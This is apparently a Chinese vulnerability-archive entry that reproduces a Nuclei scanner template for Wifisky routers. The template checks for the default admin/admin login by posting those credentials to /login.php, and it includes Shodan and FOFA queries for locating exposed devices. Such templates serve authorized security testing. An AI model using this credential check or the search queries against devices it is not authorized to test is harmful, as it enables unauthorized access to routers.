---
title: 'wifisky-default-login: Wifisky Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: wifisky
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wifisky/wifisky-default-login.yaml
biupoc_url: https://poc.biu.life/ti/HsB_114fyD6QiJn-99xW_gOoeCcUzalVIt4SVz1h_O_g51Bst4XOWyl2BdWcwmKqDjSYRJhdckxX
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wifisky/wifisky-default-login.yaml
- https://www.cnblogs.com/hmesed/p/16206433.html
- https://securityforeveryone.com/tools/wifisky-default-password-scanner
---

# wifisky-default-login: Wifisky Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HsB_114fyD6QiJn-99xW_gOoeCcUzalVIt4SVz1h_O_g51Bst4XOWyl2BdWcwmKqDjSYRJhdckxX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wifisky
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wifisky default admin credentials were discovered.

## PoC

```yaml
id: wifisky-default-login

info:
  name: Wifisky Default Login
  author: pikpikcu
  severity: high
  description: Wifisky default admin credentials were discovered.
  reference:
    - https://securityforeveryone.com/tools/wifisky-default-password-scanner
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"WIFISKY-7层流控路由器"
    fofa-query: app="WIFISKY-7层流控路由器"
  tags: default-login,wifisky,vuln

http:
  - raw:
      - |
        POST /login.php?action=login&type=admin HTTP/1.1
        Host: {{Hostname}}
        Accept: */*
        X-Requested-With: XMLHttpRequest
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        Connection: close

        username={{username}}&password={{password}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "text/html"
        part: header

      - type: word
        words:
          - '"success":"true"'
          - '"data":'
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502207fb47bdab7f56f3eecf08ddcd5bb58f89cdd8c5f38e9e99ad1e9d94292bf12a202210092adcc8d459151e765e3a0931f646e00c9370a991aa38cca2a085f6da82dda44:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wifisky-default-login-wifisky-default-login.yaml`](../../pocs/2025/2025_wifisky-default-login-wifisky-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wifisky/wifisky-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wifisky/wifisky-default-login.yaml
- https://www.cnblogs.com/hmesed/p/16206433.html
- https://securityforeveryone.com/tools/wifisky-default-password-scanner
